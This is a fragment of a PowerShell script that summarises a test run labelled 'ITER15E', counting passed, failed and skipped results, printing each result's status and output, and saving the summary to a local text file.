Write-Output "=== ITER15E MEGA RESULTS SUMMARY ==="
Write-Output "========================================"
$pass = 0; $fail = 0; $skip = 0; $total = 0
foreach ($key in ($results.Keys | Sort-Object)) {
    $total++
    $r = $results[$key]
    if ($r.Status -eq 'Succeeded') { $pass++ } elseif ($r.Status -eq 'SKIPPED') { $skip++ } else { $fail++ }
}
Write-Output "TOTAL_TESTS: $total"
Write-Output "PASS: $pass FAIL: $fail SKIP: $skip"
Write-Output "RATE: $([math]::Round($pass/$total*100))%"

foreach ($key in ($results.Keys | Sort-Object)) {
    $r = $results[$key]
    Write-Output "`n--- $key ---"
    Write-Output "Status: $($r.Status)"
    Write-Output "Time: $($r.Timestamp)"
    Write-Output "Output:"
    Write-Output $r.Output
}

$resultsFile = "C:\Users\akefa\.claude\plans\iter15e_results.txt"
$sb = [System.Text.StringBuilder]::new()
[void]$sb.AppendLine("=== ITER15E MEGA RESULTS ===")
[void]$sb.AppendLine("TOTAL=$total PASS=$pass FAIL=$fail SKIP=$skip RATE=$([math]::Round($pass/$total*100))%")
[void]$sb.AppendLine("TIMESTAMP=$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')")
[void]$sb.AppendLine("")
foreach ($key in ($results.Keys | Sort-Object)) {
    $r = $results[$key]
    [void]$sb.AppendLine("--- $key ---")
    [void]$sb.AppendLine("Status: $($r.Status)")
    [void]$sb.AppendLine("Time: $($r.Timestamp)")
    [void]$sb.AppendLine("Output:")
    [void]$sb.AppendLine($r.Output)
    [void]$sb.AppendLine("")
}
try { [IO.File]::WriteAllText($resultsFile, $sb.ToString()) } catch { $sb.ToString() | Out-File $resultsFile -Force }
Write-Output "`nResults saved to: $resultsFile"
Write-Output "END: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"
